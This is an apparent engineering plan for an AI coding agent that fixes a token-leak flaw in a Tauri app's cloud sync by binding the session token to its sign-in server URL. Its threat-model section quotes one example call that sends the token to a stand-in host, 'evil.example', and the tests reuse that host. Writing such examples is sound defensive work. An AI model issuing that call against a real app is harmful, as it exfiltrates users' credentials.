# Plan 014: Bind the cloud session token to the server URL that issued it

> **Executor instructions**: Follow this plan step by step. Run every
> verification command and confirm the expected result before moving to the
> next step. If anything in "STOP conditions" occurs, stop and report.
>
> **Drift check (run first)**: `git diff --stat 7078aa5..HEAD -- src-tauri/src/commands/cloud/mod.rs src-tauri/src/core/secure_store.rs src/core/api/cloud.ts`
> Re-read the excerpts on any change.

## Status

- **Priority**: P1
- **Effort**: S–M
- **Risk**: LOW
- **Depends on**: none
- **Category**: security
- **Planned at**: commit `7078aa5`, 2026-12-08

## Why this matters

The cloud session token is a long-lived bearer credential for the user's
self-hosted team server. Four IPC commands accept a `server_url` from the
frontend and send that token to it:

- `cloud_list_workspaces(server_url)`
- `cloud_bind_workspace(server_url, workspace_id)` — also persists the chosen
  URL as the account server for all later sync/collab traffic
- `cloud_list_invitations(server_url)`
- `cloud_accept_invitation(server_url, …)` / `cloud_reject_invitation(server_url, …)`

`validate_server_url` only enforces “public HTTPS” (or loopback HTTP). A
compromised renderer — the threat model `path_safety` and the export-dialog
approval set already assume — can exfiltrate the token with one
`invoke('cloud_list_workspaces', { serverUrl: 'https://evil.example' })`, or
rebind sync to an attacker host and receive future pushes (token + outbox).

## Current state

- `src-tauri/src/commands/cloud/mod.rs:185-199` — `validate_server_url`.
- `:239-253` — `cloud_list_workspaces` uses the caller URL + stored token.
- `:260-300` — `cloud_bind_workspace` uses the same and persists
  `Account { server_url: base, … }` via `sync_ops::bind`.
- `:437-478` — invitation commands use the caller URL + stored token.
- `:206-236` — `cloud_device_poll(server_url, device_code)` stores the token on
  approval.
- `:138-147` — `session_token` / `store_session_token` use
  `secure_store::accounts::cloud_session_token()`.
- `src-tauri/src/core/secure_store.rs:633-662` — the account-name module; add a
  sibling function here.
- `lib.rs:386-392` — the commands are registered and callable by the main window.

## Design (implement exactly this)

Persist the URL that the sign-in flow started against, in the OS keychain next
to the token, and require every token-bearing command to present that same
normalized URL.

1. `secure_store::accounts`: add
   ```rust
   /// Origin of the cloud server whose device flow issued the session token.
   pub fn cloud_server_url() -> String { "cloud-server-url".to_string() }
   ```
2. `commands/cloud/mod.rs`:
   - `cloud_device_start`: after `validate_server_url`, store the normalized URL
     (`secure_store::set(app, &accounts::cloud_server_url(), &base)`).
     Store it **before** starting the device flow. If a different URL was stored
     previously, overwrite it and delete the old session token (signing into a
     new server invalidates the old credential); do not delete
     `cloud_account` until bind succeeds.
   - `cloud_device_poll`: call the new `require_signin_origin(&app, &server_url)?`
     instead of raw `validate_server_url`.
   - `cloud_list_workspaces`, `cloud_bind_workspace`,
     `cloud_list_invitations`, `cloud_accept_invitation`,
     `cloud_reject_invitation`: same replacement.
   - Add:
     ```rust
     /// Normalized URL that issued the stored session token.
     ///
     /// Falls back to the bound account's server URL for installs signed in
     /// before this field existed.
     fn signin_origin(app: &AppHandle) -> Option<String> {
         secure_store::get(app, &secure_store::accounts::cloud_server_url())
             .ok().flatten()
             .or_else(|| sync_ops::account(app).ok().flatten().map(|a| a.server_url))
     }

     fn require_signin_origin(app: &AppHandle, requested: &str) -> Result<String, String> {
         let normalized = validate_server_url(requested)?;
         let stored = signin_origin(app).ok_or_else(|| crate::ierr!(
             "尚未完成云同步登录，请重新登录",
             "Cloud sign-in has not completed; sign in again"))?;
         if stored.trim_end_matches('/') != normalized {
             return Err(crate::ierr!(
                 "服务器地址与本次登录的来源不一致，已拒绝发送登录凭证",
                 "The server URL does not match the sign-in origin; refusing to send the session token"));
         }
         Ok(normalized)
     }
     ```
   - `cloud_logout`: also delete the stored URL via the existing
     `secure_store::delete(app, &accounts::cloud_server_url())` (see
     `core/secure_store.rs:618`) so a later sign-in starts clean.
3. `commands/cloud/mod.rs` unit tests: add a pure test for the comparison
   (`normalize` + trailing slash). Keep it AppHandle-free by testing a small
   helper `fn same_origin(stored: &str, requested: &str) -> bool` extracted from
   `require_signin_origin`.

Do **not** remove the `server_url` parameters — command signatures are public
API. Validation + origin binding is the fix.

## Commands you will need

| Purpose     | Command                                                                                  | Expected on success |
| ----------- | ---------------------------------------------------------------------------------------- | ------------------- |
| Format      | `cargo +stable fmt --manifest-path src-tauri/Cargo.toml`                                 | exit 0              |
| Clippy      | `cargo +stable clippy --all-targets --manifest-path src-tauri/Cargo.toml -- -D warnings` | exit 0              |
| Cloud tests | `cargo +stable test --manifest-path src-tauri/Cargo.toml commands::cloud`                | all pass            |
| Typecheck   | `npm run typecheck`                                                                      | exit 0              |

## Scope

**In scope**

- `src-tauri/src/commands/cloud/mod.rs`
- `src-tauri/src/core/secure_store.rs` (account name only)

**Out of scope**

- Frontend call sites (they already pass the same URL).
- `cloud_device_start`'s network behavior.
- Outbox/payload logic (plan 015).
- Any keychain format migration beyond the fallback above.

## Git workflow

- Branch: `advisor/014-cloud-token-origin`
- Commit: `fix(security): bind the cloud session token to its sign-in origin`
- Do not push or open a PR unless instructed.

## Steps

### Step 1: Add the keychain account + helpers

Implement `cloud_server_url`, `signin_origin`, `require_signin_origin`, and the
pure `same_origin` helper. Confirm the existing secure-store delete function
name and use it in logout.

**Verify**: `cargo +stable check --manifest-path src-tauri/Cargo.toml` → exit 0.

### Step 2: Wire device start/poll

`cloud_device_start` stores the normalized URL; `cloud_device_poll` requires it.
When overwriting a different stored URL, delete the old token before starting.

**Verify**: `cargo +stable test --manifest-path src-tauri/Cargo.toml commands::cloud` → compiler + existing tests pass.

### Step 3: Wire the token-bearing commands

Replace raw validation with `require_signin_origin` in the five commands listed
above (bind, list workspaces, list invitations, accept, reject). Keep the
returned normalized `base` for the HTTP calls and the persisted `Account`.

**Verify**: `cargo +stable clippy --all-targets --manifest-path src-tauri/Cargo.toml -- -D warnings` → exit 0.

### Step 4: Logout cleanup + tests

Delete the stored origin on logout. Add tests:

```rust
#[test]
fn same_origin_ignores_trailing_slash() { ... }

#[test]
fn same_origin_rejects_a_different_host() {
    assert!(!same_origin("https://aio.example", "https://evil.example"));
    assert!(!same_origin("https://aio.example", "https://aio.example:8443"));
}
```

**Verify**: `cargo +stable test --manifest-path src-tauri/Cargo.toml commands::cloud` → pass.

### Step 5: Manual smoke (report, don't claim if not run)

In `npm run tauri dev`: Settings → Team settings → sign in against the real
server; verify workspace list and bind still work; then (temporary local test)
call `cloudListWorkspaces('https://example.com')` from the devtools console and
confirm it is rejected. Remove nothing from the code for this test.

## Test plan

- Pure `same_origin` tests (above).
- Existing cloud tests must stay green; no network tests.

## Done criteria

- [ ] `cargo +stable test --manifest-path src-tauri/Cargo.toml commands::cloud` passes, including `same_origin` tests
- [ ] `cargo +stable clippy --all-targets --manifest-path src-tauri/Cargo.toml -- -D warnings` exits 0
- [ ] `npm run typecheck` exits 0
- [ ] `grep -n "validate_server_url(&server_url)" src-tauri/src/commands/cloud/mod.rs` no longer appears in token-bearing commands (only in `cloud_device_start`)
- [ ] Only in-scope files modified
- [ ] `plans/README.md` status row updated

## STOP conditions

- Stop if `secure_store` has no delete API (report; adding one is a separate
  security-sensitive change).
- Stop if the existing sign-in UI intentionally supports switching servers
  without re-authenticating; that changes the flow and needs a product decision.
- Stop if `sync_ops::account` cannot be called from a synchronous helper context
  used by `require_signin_origin` (then read the account once in each command
  and pass it in).

## Maintenance notes

- Any new token-bearing cloud command must call `require_signin_origin`; add it
  to the review checklist for the cloud module.
- If cloud sync ever supports multiple servers, replace the single keychain
  entry with a (server → token) map; the origin check becomes a lookup.
- The fallback to `cloud_account.server_url` is a compatibility path, not a
  permanent second source of truth.
